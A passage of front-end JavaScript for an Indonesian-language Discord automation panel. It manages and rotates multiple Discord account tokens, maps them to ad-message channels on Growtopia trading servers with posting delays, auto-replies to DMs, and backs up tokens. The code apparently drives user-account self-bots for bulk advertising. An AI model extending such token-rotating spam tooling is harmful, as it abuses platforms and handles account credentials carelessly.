        sn.innerHTML='<option value="-">[-] Lepas / Kosongkan Token</option><option value="0">[0] Rotasi Token Bebas</option>'+optsSn;
        if(curSn && Array.from(sn.options).some(o=>o.value===curSn))sn.value=curSn;
      }
    }
  }catch(e){}
}
async function muatCatcher(){let r=await api('/api/catcher',{aksi:'status'});if(!r.ok)return;let b=document.getElementById('btnTogCatcher'),bd=document.getElementById('bdCatcher'),ar=document.getElementById('btnArCatcher'),wh=document.getElementById('whCatcher'),lg=document.getElementById('logCatcher');if(b){b.innerText=r.aktif?'⏹️ Matikan ('+r.total+' Masuk)':'▶️ Aktifkan Catcher';b.className=r.aktif?'btn btn-stop':'btn btn-go';}if(bd){bd.innerText=r.aktif?'ON':'OFF';bd.className='m-st '+(r.aktif?'st-on':'');}if(ar)ar.innerText='🤖 Auto-Reply: '+(r.ar?'ON':'OFF');if(wh&&!wh.value)wh.value=r.wh||'';if(lg)lg.innerHTML=(r.riwayat&&r.riwayat.length)?r.riwayat.map(x=>'<div style="padding:3px 0;border-bottom:1px solid #1e293b;font-size:11px">'+x+'</div>').join(''):'Belum ada DM/Mention tertangkap.';}
async function aksiCatcher(aksi,ex){let r=await api('/api/catcher',Object.assign({aksi:aksi},ex||{}));if(r.msg)tampilPopupModern(r.ok,'Catcher',r.msg);await muatCatcher();}
async function muatStatusToken(){let el=document.getElementById('listTokenStatus');if(!el)return;el.innerHTML='⏳ Mengecek...';let r=await api('/api/info_tokens');if(!r.items||!r.items.length){el.innerHTML='Belum ada token.';return;}el.innerHTML=r.items.map((x,i)=>`<div style="display:flex;justify-content:space-between;align-items:center;padding:4px 0;border-bottom:1px solid #1e293b"><div><span style="color:#38bdf8">[#${x.no}]</span> ${x.mask} <b style="color:${x.aktif?'#4ade80':'#f87171'}">${x.aktif?'✔':'✖'} ${x.ket}</b></div><button onclick="hapusTokenKe(${i+1})" style="background:#ef4444;color:#fff;border:none;border-radius:4px;padding:2px 7px;font-size:11px">🗑️</button></div>`).join('');}
async function hapusTokenKe(no){let ok=await tanyaPopupModern("Hapus Token","Yakin ingin menghapus Token #"+no+"?","🗑️ Hapus Token");if(!ok)return;let r=await api('/api/hapus_token_ke',{idx:no});tampilPopupModern(r.ok,"Hapus Token",r.msg);firstLoad=true;await refresh();await muatStatusToken();await isiDropdownTokenAktif();}
async function tambahTokenBaru(){
  let inp = document.getElementById('inputTambahTk');
  let val = (inp.value || '').trim().replace(/^["']|["']$/g, '');
  if(!val){ tampilPopupModern(false,'Token Kosong','Masukkan token Discord terlebih dahulu!'); return; }
  let area = document.getElementById('tokensArea');
  let list = (area.value || '').split(/\r?\n/).map(x => x.trim()).filter(Boolean);
  if(list.includes(val)){ tampilPopupModern(false,'Duplikat','⚠️ Token tersebut sudah ada di daftar!'); inp.value=''; return; }
  list.push(val);
  area.value = list.join('\n');
  inp.value = '';
  await simpanTokens();
}
async function simpanTokens(){let r=await api('/api/simpan_token',{tokens:document.getElementById('tokensArea').value});tampilPopupModern(r.ok,'Simpan Token',r.msg);firstLoad=true;await refresh();await muatStatusToken();await isiDropdownTokenAktif();}
async function cekTokenMati(){let r=await api('/api/cek_token');tampilPopupModern(r.ok,'Cek Status Token',r.msg);firstLoad=true;await refresh();await muatStatusToken();await isiDropdownTokenAktif();}
let _allMapItems=[], _allFiles=[];
function bersihNama(s){
  let raw = (s || "").replace(/\.txt$/i, "");
  let x = raw.split(String.fromCharCode(65533)).join("").replace(/^[0-9]+[_\-\s]*/, "").replace(/^[•\-\s]+/, "").replace(/_/g, " ").trim() || raw;
  if(/^[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}]/u.test(x)) return x;
  let low = x.toLowerCase(), ico = "📌";
  const map = [
    ["advertis","📢"],["high-class","💎"],["high class","💎"],["guild","🏰"],["annual","🎉"],["monthly","🗓️"],
    ["general","🛍️"],["cloth","👕"],["fish","🎣"],["rod","🎣"],["bait","🎣"],["build","🧱"],["farm","🌱"],
    ["cook","🍳"],["food","🍔"],["surg","🩺"],["med","🩺"],["startopia","🚀"],["star","🛸"],["service","🛠️"],
    ["world","🌍"],["vip","👑"],["supplier","🤝"],["find","🤝"],["bfg","⛏️"],["bbm","⛽"],["ssp","🌱"],
    ["rsp","📦"],["auction","🔨"],["growtoken","🪙"],["rare","✨"],["subscript","🎟️"],["iot","🔮"],
    ["legend","🐉"],["unobtain","🌌"],["marvel","⚡"],["clash","⚔️"],["daily","📅"],["anomal","🌀"],
    ["winter","❄️"],["harvest","🎃"],["summer","☀️"],["cinco","🌮"],["patrick","☘️"],["equinox","🌓"],
    ["pineapple","🍍"],["lunar","🏮"],["anniv","🎂"],["halloween","👻"],["valentine","💝"],["thanksgiv","🦃"],
    ["ubiweek","🎮"],["wildlife","🦁"],["garuda","🦅"],["grow4good","🎗️"],["balloon","🎈"],["assassin","🗡️"],
    ["beach","🏖️"],["ancestral","🏺"],["blast","💥"],["consum","🧪"],["crime","🦹"],["crystal","🔮"],
    ["dungeon","🗝️"],["gem","💎"],["growmoji","😎"],["jammer","📡"],["locke","🧳"],["lock","🔒"],
    ["machine","⚙️"],["mine","⛏️"],["comet","☄️"],["fossil","🦴"],["geiger","☢️"],["ghost","👻"],
    ["mutant","🧬"],["quest","📜"],["tournament","🏆"],["voucher","🎫"],["wolf","🐺"],["zombie","🧟"],
    ["wing","🪽"],["pet","🐾"],["seed","🌾"],["block","🧱"],["vend","🏪"],["hat","👕"],["shirt","👕"]
  ];
  for(let [k,v] of map){ if(low.includes(k)){ ico = v; break; } }
  return ico + " " + x;
}
function _getGabunganMapItems(){
  let byFile = {};
  (_allMapItems || []).forEach(x => {
    let f = (x.file || "").replace(/\\/g, "/");
    if(f) byFile[f] = Object.assign({}, x, {file: f});
  });
  (_allFiles || []).forEach(rawF => {
    let f = (rawF || "").replace(/\\/g, "/");
    if(!f || byFile[f]) return;
    let st = (_stP && _stP[rawF]) || (_stP && _stP[f]) || {};
    byFile[f] = { key: st.key || f, file: f, token_ke: st.token_ke || "1" };
  });
  return Object.values(byFile);
}
async function muatPemetaan(){
  let el=document.getElementById('boxMapCh'); if(!el)return;
  el.innerHTML='⏳ Memuat daftar channel...';
  try{
    let r=await api('/api/daftar_pemetaan');
    _allMapItems=r.items||[];
    if(!_allFiles.length){ try{ let rf=await api('/api/list_pesan'); _allFiles=rf.files||[]; }catch(e){} }
    let gabungan=_getGabunganMapItems();
    if(!gabungan.length){el.innerHTML='Belum ada channel terpetakan.';return;}
    filterMapSrv();
  }catch(e){el.innerHTML='Gagal memuat: '+e;}
}
function filterMapSrv(){
  let srv=document.getElementById('mapSrv').value;
  let listSrv=_getGabunganMapItems().filter(x=>!srv||(x.file.startsWith(srv)||x.file.indexOf('/'+srv)!==-1));
  let kats=[...new Set(listSrv.map(x=>{let p=x.file.split('/');return p.length>=3?p[1]:'__UMUM__';}))];
  let sk=document.getElementById('mapKat');
  sk.innerHTML='<option value="">🌐 Semua Kategori</option>';
  kats.forEach(k=>{
    let o=document.createElement('option'); o.value=k;
    o.text=(k==='__UMUM__'?'📌 Umum / Utama':bersihNama(k));
    sk.appendChild(o);
  });
  renderMapSub();
}
function renderMapSub(){
  let srv=document.getElementById('mapSrv').value, kat=document.getElementById('mapKat').value;
  let el=document.getElementById('boxMapCh');
  let listSrv=_getGabunganMapItems().filter(x=>!srv||(x.file.startsWith(srv)||x.file.indexOf('/'+srv)!==-1));
  if(!kat){
    let grp={};
    listSrv.forEach(x=>{ let p=x.file.split('/'), k=p.length>=3?p[1]:'__UMUM__'; (grp[k]=grp[k]||[]).push(x.key); });
    let kats=Object.keys(grp);
    if(!kats.length){el.innerHTML='Tidak ada kategori.';return;}
    el.innerHTML=kats.map(k=>{
      let nm=k==='__UMUM__'?'📌 Umum / Utama':bersihNama(k);
      return `<label style="display:flex;align-items:center;justify-content:space-between;gap:8px;padding:7px 4px;border-bottom:1px solid #1e293b"><span style="display:flex;align-items:center;gap:8px;min-width:0"><input type="checkbox" class="chk-map" data-keys="${grp[k].join('||')}" style="width:auto;margin:0"><b>${nm}</b></span><span style="color:#94a3b8;font-size:11px;background:#0f172a;padding:2px 7px;border-radius:99px;border:1px solid #334155">${grp[k].length} Sub-Ch</span></label>`;
    }).join('');
    return;
  }
  let subs=listSrv.filter(x=>{let p=x.file.split('/');return (p.length>=3?p[1]:'__UMUM__')===kat;});
  if(!subs.length){el.innerHTML='Tidak ada sub-channel.';return;}
  el.innerHTML=subs.map(x=>{
    let tkStr=Array.isArray(x.token_ke)?x.token_ke.join(','):(x.token_ke||'1');
    let nm=bersihNama(x.file.split('/').pop().replace(/\.txt$/i,''));
    return `<label style="display:flex;align-items:center;justify-content:space-between;gap:8px;padding:6px 4px;border-bottom:1px solid #1e293b"><span style="display:flex;align-items:center;gap:8px;min-width:0"><input type="checkbox" class="chk-map" data-keys="${x.key}" style="width:auto;margin:0"><span>${nm}</span></span><b style="color:#38bdf8;font-size:11px;background:rgba(56,189,248,.12);padding:2px 7px;border-radius:99px">Tk:${tkStr}</b></label>`;
  }).join('');
}
function toggleCentangSemuaMap(){
  let boxes=[...document.querySelectorAll('.chk-map')];
  if(!boxes.length)return;
  let adaKosong=boxes.some(b=>!b.checked);
  boxes.forEach(b=>b.checked=adaKosong);
}
async function petakanTerpilih(){
  let boxes=document.getElementById('boxMapCh').querySelectorAll('input[type="checkbox"]:checked');
  let keys=[];
  boxes.forEach(b=>{
    let dk=b.getAttribute('data-keys')||"";
    dk.split('||').forEach(k=>{if(k)keys.push(k);});
  });
  if(!keys.length){tampilPopupModern(false,"Pilih Target","⚠️ Centang minimal 1 kategori atau sub-channel terlebih dahulu!");return;}
  let r=await api('/api/petakan_terpilih',{keys:keys,token_ke:document.getElementById('selTkVal').value});
  tampilPopupModern(r.ok,'Pemetaan Token',r.msg);
  let srv=document.getElementById('mapSrv').value, kat=document.getElementById('mapKat').value;
  await muatPemetaan();
  document.getElementById('mapSrv').value=srv; filterMapSrv();
  document.getElementById('mapKat').value=kat; renderMapSub();
}
function isiKatMassal(){let srv=document.getElementById('massSrv').value,mk=document.getElementById('massKat');if(!mk)return;let list=_allFiles.filter(f=>!srv||(f.startsWith(srv)||f.indexOf('/'+srv)!==-1));let kats=[...new Set(list.filter(f=>f.split('/').length>=3).map(f=>f.split('/')[1]))];mk.innerHTML='<option value="">🌐 Semua Kategori</option>'+kats.map(k=>`<option value="${k}">${bersihNama(k)}</option>`).join('');}
async function setJedaMassal(){let r=await api('/api/jeda_massal',{server:document.getElementById('massSrv').value,kat:document.getElementById('massKat').value,jeda:document.getElementById('massJeda').value});tampilPopupModern(r.ok,'Info',r.msg);}
async function setTkMassal(){let r=await api('/api/token_massal',{server:document.getElementById('massSrv').value,kat:document.getElementById('massKat').value,token_ke:document.getElementById('massTk').value});tampilPopupModern(r.ok,'Info',r.msg);muatPemetaan();}
async function muatDaftarFile(){
  if(!Object.keys(_stP).length) await segarkanPesan();
  let r=await api('/api/list_pesan');
  _allFiles=r.files||[];
  ubahSrvPesan();
  if(typeof filterMapSrv==='function')filterMapSrv();
  if(typeof isiKatMassal==='function')isiKatMassal();
}
function labelFileCh(f){
  let raw=f.split('/').pop().replace(/\.txt$/i,'');
  let m=raw.match(/_tk(\d+)$/i);
  let base=bersihNama(raw.replace(/_tk\d+$/i,''));
  return m?(base+' [DUP:Tk#'+m[1]+']'):base;
}
function ubahSrvPesan(){
  if((!_allFiles || !_allFiles.length) && _stP && Object.keys(_stP).length){
    _allFiles = Object.keys(_stP).sort();
  }
  let srv=document.getElementById("pilihSrv").value;
  let listSrv=_allFiles.filter(f=>(f.startsWith(srv)||f.indexOf("/"+srv)!==-1));
  let jmlHijau=listSrv.filter(f=>(_stP[f]||{}).status==="hijau").length;
  let jmlChidSrv=listSrv.filter(f=>{let st=(_stP[f]||{}).status; return st==="hijau"||st==="kuning";}).length;
  let kats=["__UMUM__", ...new Set(listSrv.filter(f=>f.split("/").length>=3).map(f=>f.split("/")[1]))];
  let sk=document.getElementById("pilihKat");sk.innerHTML="";
  kats.forEach(k=>{
    let o=document.createElement("option");
    o.value=k;
    if(k==="__UMUM__"){
      o.text=`📌 Umum / Utama (${jmlHijau} Siap • ${jmlChidSrv}/${listSrv.length} ChID)`;
    } else {
      let subKat=listSrv.filter(f=>{let p=f.split("/"); return p.length>=3 && p[1]===k;});
      let tot=subKat.length;
      let ada=subKat.filter(f=>{let st=(_stP[f]||{}).status; return st==="hijau"||st==="kuning";}).length;
      let belum=tot-ada;
      let ket = tot===0 ? "" : (belum===0 ? ` (✅ Lengkap ${ada}/${tot} ChID)` : (ada===0 ? ` (❌ 0/${tot} ChID)` : ` (⚠️ ${ada}/${tot} ChID • ${belum} Belum)`));
      o.text=bersihNama(k)+ket;
    }
    sk.appendChild(o);
  });
  ubahKatPesan();
}
function ubahKatPesan(){
  let srv=document.getElementById("pilihSrv").value, kat=document.getElementById("pilihKat").value;
  let subs=_allFiles.filter(f=>{
    if(!(f.startsWith(srv)||f.indexOf("/"+srv)!==-1))return false;
    if(kat==="__UMUM__") return (_stP[f]||{}).status==="hijau";
    let p=f.split("/");
    return p.length>=3 && p[1]===kat;
  });
  let sf=document.getElementById("pilihFile");sf.innerHTML="";
  subs.forEach(f=>{
    let o=document.createElement("option");
    o.value=f;
    let st=(_stP[f]||{}).status||"merah";
    let ico=st==="hijau"?" 🟢 [Siap]":(st==="kuning"?" 🟡 [ChID Ada]":" 🔴 [Belum Ada ChID]");
    o.text=labelFileCh(f)+ico;
    sf.appendChild(o);
  });
  if(subs.length){muatIsiPesan();}
  else{document.getElementById("isiPesan").value="";document.getElementById("cidInput").value="";}
}
async function muatIsiPesan(){let f=document.getElementById('pilihFile').value;if(!f)return;let r=await api('/api/baca_pesan',{file:f});document.getElementById('isiPesan').value=r.isi||"";document.getElementById('cidInput').value=r.cid||"";document.getElementById('jedaInput').value=r.jeda||0;document.getElementById('tkKeInput').value=r.token_ke||"1";}
async function simpanPesan(){let r=await api('/api/simpan_pesan',{file:document.getElementById('pilihFile').value,isi:document.getElementById('isiPesan').value,cid:document.getElementById('cidInput').value,jeda:document.getElementById('jedaInput').value,token_ke:document.getElementById('tkKeInput').value});tampilPopupModern(r.ok,'Info',r.msg);refresh();segarkanPesan();}
async function hapusCidFile(){let fn=document.getElementById('pilihFile').value;let ok=await tanyaPopupModern('Hapus Channel ID', 'Hapus Channel ID pada file ' + fn + '?', '🗑️ Hapus ChID');if(!ok)return;let r=await api('/api/hapus_cid_file',{file:fn});tampilPopupModern(r.ok, 'Hapus Channel ID', r.msg);muatIsiPesan();segarkanPesan();}
let _pmResolve = null;
function tutupPopupModern(val){
  let m = document.getElementById('petongModal');
  if(m) m.style.display = 'none';
  if(_pmResolve){ let fn = _pmResolve; _pmResolve = null; fn(val); }
}
window.alert = function(msg){
  let s = String(msg || '');
  let isErr = s.startsWith('❌') || s.startsWith('⚠️') || s.toLowerCase().includes('gagal') || s.toLowerCase().includes('kosong') || s.toLowerCase().includes('tidak');
  tampilPopupModern(!isErr, isErr ? 'Perhatian' : 'Informasi', s);
};
function tampilPopupModern(ok, judul, pesan){
  let m = document.getElementById('petongModal');
  if(!m){ alert(pesan); return; }
  document.getElementById('pmIcon').innerText = ok ? '✅' : '❌';
  document.getElementById('pmTitle').innerText = judul || (ok ? 'Berhasil' : 'Gagal');
  document.getElementById('pmTitle').style.color = ok ? '#34d399' : '#f87171';
  document.getElementById('pmMsg').innerText = pesan || '';
  document.getElementById('pmCancel').style.display = 'none';
  document.getElementById('pmOk').style.display = 'block'; document.getElementById('pmOk').innerText = 'OK, Mengerti';
  _pmResolve = null;
  m.style.display = 'flex';
}
function tanyaPopupModern(judul, pesan, teksOk, ikon='🧹'){
  return new Promise(res => {
    let m = document.getElementById('petongModal');
    if(!m){ res(confirm(pesan)); return; }
    document.getElementById('pmIcon').innerText = ikon || '🧹';
    document.getElementById('pmTitle').innerText = judul;
    document.getElementById('pmTitle').style.color = '#fbbf24';
    document.getElementById('pmMsg').innerText = pesan;
    document.getElementById('pmCancel').style.display = 'block';
    document.getElementById('pmOk').style.display = 'block';
    document.getElementById('pmOk').innerText = teksOk || 'Ya, Lanjutkan';
    _pmResolve = res;
    m.style.display = 'flex';
  });
}
function cekPilihSrvChid(){
  let s = document.getElementById("srvChid")?.value || "";
  let v = document.getElementById("vchChid");
  let b = document.getElementById("btnTerapkanVch");
  if(v){ v.disabled = !s; v.placeholder = s ? "Tempel kode/link voucher Gist di sini..." : "Pilih server target di atas terlebih dahulu..."; }
  if(b){ b.disabled = !s; b.style.opacity = s ? "1" : "0.5"; }
}
async function imporChid(){
  let srvVal = document.getElementById("srvChid")?.value || "";
  if(!srvVal){ tampilPopupModern(false, "Pilih Server Dulu", "Silakan pilih Server Target (Nemo / iHemo / Keduanya) terlebih dahulu sebelum menerapkan voucher!"); return; }
  let vEl = document.getElementById("vchChid");
  if(!vEl.value.trim()){ tampilPopupModern(false, "Voucher Kosong", "Silakan tempel link atau kode voucher CHID terlebih dahulu!"); return; }
  tampilPopupModern(true, "Memproses Voucher...", "Sedang mengunduh dan menerapkan seluruh Channel ID, harap tunggu...");
  let pmIco = document.getElementById("pmIcon");
  let pmOk = document.getElementById("pmOk");
  let pmMod = document.getElementById("petongModal");
  if(pmIco) pmIco.innerText = "⏳";
  if(pmOk) pmOk.style.display = "none";
  if(pmMod) pmMod.dataset.locked = "1";
  let r = await api("/api/impor_chid",{voucher:vEl.value,server_pilihan:srvVal});
  if(pmOk) pmOk.style.display = "block";
  if(pmMod) delete pmMod.dataset.locked;
  let beneranOk = !!(r.ok && r.msg && !/gagal|⚠️|❌/i.test(r.msg));
  if(beneranOk){ vEl.value = ""; }
  tampilPopupModern(beneranOk, beneranOk ? "Impor CHID Berhasil!" : "Impor CHID Gagal", r.msg);
  refresh();
  segarkanPesan();
}
async function salinSrv(arah){let timpa=document.getElementById('modeSalinSrv').value==="1";let label=arah===1?'Nemo ➔ iHemo':'iHemo ➔ Nemo';let modeTxt=timpa?'TIMPA SEMUA isi pesan tujuan':'isi channel yang masih kosong saja';let ok=await tanyaPopupModern('Salin Isi Pesan ('+label+')', 'Salin teks iklan '+label+' dengan mode '+modeTxt+'?', '🔄 Lanjutkan Salin');if(!ok)return;let r=await api('/api/salin_antar_server',{arah:arah,timpa:timpa});tampilPopupModern(r.ok, 'Salin Antar-Server', r.msg);segarkanPesan();}
async function bersihDuplikat(){let ok=await tanyaPopupModern('Hapus Duplikat File', 'Hapus seluruh file kloningan token duplikat (_tk2, _tk3, dst.)?', '🧹 Hapus File');if(!ok)return;let r=await api('/api/bersih_duplikat');tampilPopupModern(r.ok, 'Pembersihan File Duplikat', r.msg);segarkanPesan();}
async function hapusChidDuplikat(){let ok=await tanyaPopupModern('Hapus ChID Duplikat', 'Pindai seluruh channel dan hapus nomor Channel ID yang terpasang ganda?', '🧹 Bersihkan ChID');if(!ok)return;let r=await api('/api/hapus_chid_duplikat');tampilPopupModern(r.ok, 'Pembersihan ChID Duplikat', r.msg);refresh();segarkanPesan();}
async function simpanDelaySaja(){let r=await api('/api/simpan_guard',{waktu_jeda:document.getElementById('jedaGlobal').value});tampilPopupModern(r.ok,'Info',r.msg);refresh();}
async function simpanVariasiFull(rst){let r=await api('/api/simpan_variasi_full',{reset:rst,head_world:document.getElementById('fvHW').value,foot_world:document.getElementById('fvFW').value,head_dm:document.getElementById('fvHD').value,foot_dm:document.getElementById('fvFD').value,tag_sell:document.getElementById('fmtTag').value,promo_sell:document.getElementById('fmtPromo').value,loc_sell:document.getElementById('fmtLoc').value,dm_list:document.getElementById('fmtDm').value});tampilPopupModern(r.ok,'Info',r.msg);}
function renderRiwayatVF(list){let el=document.getElementById('boxRiwayatVF');if(!el)return;if(!list||!list.length){el.innerHTML='';return;}el.innerHTML='<span class="lbl" style="margin-bottom:4px">🕒 Riwayat Terakhir (Klik untuk isi, × untuk hapus):</span>'+list.map((x,i)=>{let q=x.replace(/"/g,'&quot;');return `<span style="display:inline-flex;align-items:center;background:#1e293b;border:1px solid #334155;border-radius:7px;margin:2px 5px 2px 0;overflow:hidden"><button type="button" style="background:transparent;border:none;color:#e2e8f0;padding:5px 8px;font-size:11px;cursor:pointer" onclick="pilihRiwayatVF(this.dataset.kw)" data-kw="${q}">${x}</button><button type="button" style="background:#ef4444;border:none;color:#fff;padding:5px 7px;font-size:11px;font-weight:bold;cursor:pointer" onclick="hapusRiwayatVF(this.dataset.kw)" data-kw="${q}">×</button></span>`;}).join('');}
async function hapusRiwayatVF(kw){let r=await api('/api/vf_hapus_riwayat',{item:kw});if(r.ok)renderRiwayatVF(r.riwayat);}
function pilihRiwayatVF(kw){let el=document.getElementById('vfItem');el.value=kw;el.focus();}
async function muatRiwayatVF(){try{let r=await api('/api/vf_riwayat');if(r.ok)renderRiwayatVF(r.riwayat);}catch(e){}}
function toggleFormVF(buka){let w=document.getElementById('wrapFormVF'),btn=document.getElementById('btnToggleFormVF'),box=document.getElementById('boxVF');if(!w||!btn)return;w.style.display=buka?'block':'none';btn.style.display=buka?'none':'block';if(box)box.style.height='auto';}
let _vfItems=[];
function escH(s){return String(s||'').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');}
function bukaDetailVF(idx){
  let it=_vfItems[idx]; if(!it)return;
  let box=document.getElementById('boxVF');
  let wClean=it.wld.replace(/^DM\s*:\s*/i,'');
  box.innerHTML=`<div style="background:#0f172a;border:1px solid #38bdf8;border-radius:10px;padding:10px"><div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px"><b style="color:#38bdf8">📄 DETAIL PESAN [${it.no}]</b><button class="btn btn-sec" style="width:auto;padding:4px 10px;margin:0;font-size:11px" onclick="renderHasilVF()">⬅️ Kembali</button></div><div style="font-size:12px;color:#cbd5e1;margin-bottom:8px;line-height:1.5">💰 Harga: <b style="color:#4ade80">${escH(it.hrg)}</b><br>🌍 World/DM: <b style="color:#fbbf24">${escH(it.wld)}</b><br>📂 Channel: <b>#${escH(it.sub)}</b> • 👤 @${escH(it.usr)}</div><div style="background:#1e293b;border:1px solid #334155;border-radius:8px;padding:10px;color:#f8fafc;white-space:pre-wrap;font-size:12px;line-height:1.45">${escH(it.full)}</div><div class="row" style="margin-top:8px"><button class="btn btn-go" style="margin:0;padding:8px;font-size:12px" onclick="navigator.clipboard?.writeText('${wClean.replace(/'/g,"\'")}');alert('Disalin: ${wClean.replace(/'/g,"\'")}');">📋 Salin World/User</button><button class="btn btn-sec" style="margin:0;padding:8px;font-size:12px" onclick="renderHasilVF()">🔙 Daftar Hasil</button></div></div>`;
}
let _vfHdr="";
function renderHasilVF(){
  let b=document.getElementById('boxVF');
  if(!_vfItems.length){return;}
  let cards=_vfItems.map((it,i)=>`<div onclick="bukaDetailVF(${i})" style="background:#1e293b;border:1px solid #334155;border-radius:8px;padding:9px 10px;margin-top:8px;cursor:pointer"><div style="display:flex;justify-content:space-between;align-items:center"><span style="color:#38bdf8;font-weight:bold">[${it.no}] 💰 ${escH(it.hrg)}</span><span style="color:#fbbf24;font-weight:bold;font-size:11px">🌍 ${escH(it.wld)}</span></div><div style="color:#94a3b8;font-size:11px;margin:3px 0">📂 #${escH(it.sub)} <span style="float:right;color:#38bdf8">Ketuk detail ➔</span></div><div style="color:#e2e8f0;font-size:12px">• ${escH(it.snippet)}</div></div>`).join('');
  b.innerHTML=`<div style="white-space:pre-wrap;color:#cbd5e1;font-size:12px;padding-bottom:6px;border-bottom:1px solid #334155">${escH(_vfHdr)}</div>`+cards;
}

const _GT_ITEMS=__GT_ITEMS_JSON__;
function filterGtItem(q){let box=document.getElementById('vfSuggest');if(!box)return;let s=(q||'').trim().toLowerCase();if(!s){box.style.display='none';return;}let base=s.replace(/\s+s(e(e(d)?)?)?$/,'').trim();let aw=[];_GT_ITEMS.forEach(x=>{let xl=x.toLowerCase();if(xl.startsWith(s)||xl.startsWith(base)){if(xl.startsWith(s))aw.push(x);if(!xl.endsWith(' seed')&&!/\b(wings|hat|hair|shirt|pants|shoes|cape|crown|bow|spirit|mask|robe|dress|suit|aura|scarf|gloves|boots|sword|gun|staff|pet|ride|pack|lock|token|weather|song|blast)\b/.test(xl)&&(x+' Seed').toLowerCase().startsWith(s))aw.push(x+' Seed');}});let tg=aw.length<25?_GT_ITEMS.filter(x=>!x.toLowerCase().startsWith(s)&&x.toLowerCase().includes(s)):[];let res=[...new Set(aw.concat(tg))].slice(0,25);if(!res.length){box.style.display='none';return;}box.innerHTML=res.map(x=>'<div onclick="pilihGtItem(\''+x.replace(/\\/g,'\\\\').replace(/'/g,"\\'")+'\')" style="padding:8px 10px;font-size:12.5px;color:#e2e8f0;border-bottom:1px solid #1e293b;cursor:pointer">'+x+'</div>').join('');box.style.display='block';}
function pilihGtItem(v){let i=document.getElementById('vfItem'),b=document.getElementById('vfSuggest');if(i)i.value=v;if(b)b.style.display='none';}
document.addEventListener('click',e=>{let b=document.getElementById('vfSuggest');if(b&&!e.target.closest('#vfItem')&&!e.target.closest('#vfSuggest'))b.style.display='none';});
async function cariVendFull(){let b=document.getElementById('boxVF');b.innerText="⏳ Mencari & mengurutkan harga termurah...";let r=await api('/api/vend_finder_full',{item:document.getElementById('vfItem').value,mode:document.getElementById('vfMode').value,server:document.getElementById('vfSrv').value,hal:document.getElementById('vfHal').value});if(r.ok){if(r.riwayat)renderRiwayatVF(r.riwayat);if(r.items&&r.items.length){_vfItems=r.items;_vfHdr=r.header||"";renderHasilVF();}else{_vfItems=[];b.innerText=r.hasil;}}else{b.innerText="❌ "+r.msg;}}
async function buatBackup(){
  document.getElementById('pmCancel').style.display='none';
  document.getElementById('pmOk').style.display='block';
  tampilPopupModern(true,'Membuat Backup...','Sedang mengemas token, Channel ID, dan pengaturan ke folder Download...');
  let r=await api('/api/backup_buat');
  document.getElementById('pmCancel').style.display='none';
  document.getElementById('pmOk').style.display='block';
  tampilPopupModern(r.ok,r.ok?'Backup Berhasil':'Backup Gagal',r.msg);
}
async function bukaBrowserZipHp(dirPath){
  let r=await api('/api/browse_zip',{dir:dirPath||'/sdcard/Download'}); if((!r||!r.ok)&&dirPath!=='/sdcard'){r=await api('/api/browse_zip',{dir:'/sdcard'});}
  if(!r||!r.ok){tampilPopupModern(false,'Gagal Buka Folder','Tidak dapat membaca direktori HP.');return;}
  let m=document.getElementById('petongModal');
  document.getElementById('pmIcon').innerText='📂';
  document.getElementById('pmTitle').innerText='Pilih Folder / File .ZIP';
  document.getElementById('pmTitle').style.color='#38bdf8';
  let navHtml=`<div style="font-size:11px;color:#fbbf24;background:#090d16;padding:6px 8px;border-radius:7px;margin-bottom:6px;word-break:break-all">📍 ${escH(r.dir)}</div>`;
  if(r.parent){
    navHtml+=`<button class="btn btn-sec" style="text-align:left;padding:7px 10px;margin:3px 0;font-size:12px;border:1px solid #475569" onclick="bukaBrowserZipHp('${r.parent.replace(/'/g,"\\'")}')">⬆️ <b>.. (Kembali ke Folder Atas)</b></button>`;
  }
  let dirBtns=(r.dirs||[]).map(d=>`<button class="btn btn-sec" style="text-align:left;padding:7px 10px;margin:3px 0;font-size:12px;border:1px solid #334155" onclick="bukaBrowserZipHp('${d.path.replace(/'/g,"\\'")}')">📁 <b>${escH(d.nama)}</b></button>`).join('');
  let dirRestoreBtn=r.can_restore_dir?`<button class="btn btn-go" style="text-align:center;padding:10px;margin:4px 0 6px;font-size:12.5px;border:1.5px solid #6ee7b7" onclick="eksekusiRestoreZip('${r.dir.replace(/'/g,"\\'")}')">♻️ Pulihkan Semua Data di Folder Ini</button>`:'';
  let zipBtns=dirRestoreBtn+(r.zips||[]).map(z=>`<button class="btn btn-go" style="text-align:left;padding:8px 10px;margin:4px 0;font-size:12px" onclick="eksekusiRestoreZip('${z.path.replace(/'/g,"\\'")}')">📦 <b>${escH(z.nama)}</b> <span style="font-size:10.5px;opacity:.85">(${escH(z.size)})</span></button>`).join('');
  let kosongHtml=(!dirBtns&&!zipBtns)?'<div style="color:#94a3b8;font-size:12px;padding:10px 0">Folder ini kosong.</div>':'';
  document.getElementById('pmMsg').innerHTML=`${navHtml}<div style="max-height:240px;overflow-y:auto;text-align:left">${zipBtns}${dirBtns}${kosongHtml}</div>`;
  document.getElementById('pmCancel').style.display='block';
  document.getElementById('pmOk').style.display='none';
  m.style.display='flex';
}

function pilihZipSaf(inp){
  if(!inp||!inp.files||!inp.files[0])return;
  let f=inp.files[0], rd=new FileReader();
  rd.onload=async function(){
    document.getElementById('pmOk').style.display='block';
    tampilPopupModern(true,'Memulihkan Backup...','Memproses '+f.name+'...');
    let r=await api('/api/backup_restore',{zip_b64:rd.result,nama:f.name});
    tampilPopupModern(r.ok,r.ok?'Restore Berhasil':'Restore Gagal',r.msg);
    firstLoad=true;refresh();muatStatusToken();isiDropdownTokenAktif();segarkanPesan();
  };
  rd.readAsDataURL(f);
}

function jalankanRestoreZipFile(f, inp){
  document.getElementById('pmOk').style.display='block';
  tampilPopupModern(true,'Memulihkan Backup...','Memproses '+f.name+'...');
  let rd=new FileReader();
  rd.onload=async function(){
    let r=await api('/api/backup_restore',{zip_b64:rd.result,nama:f.name});
    tampilPopupModern(r.ok,r.ok?'Restore Berhasil':'Restore Gagal',r.msg);
    if(r.ok){firstLoad=true;refresh();muatStatusToken();isiDropdownTokenAktif();segarkanPesan();}
    if(inp) inp.value='';
  };
  rd.onerror=async function(){
    try{
      let buf=await f.arrayBuffer();
      let bytes=new Uint8Array(buf), bin='';
      for(let i=0;i<bytes.byteLength;i++) bin+=String.fromCharCode(bytes[i]);
      let r=await api('/api/backup_restore',{zip_b64:btoa(bin),nama:f.name||'backup_hp.zip'});
      tampilPopupModern(r.ok,r.ok?'Restore Berhasil':'Restore Gagal',r.msg);
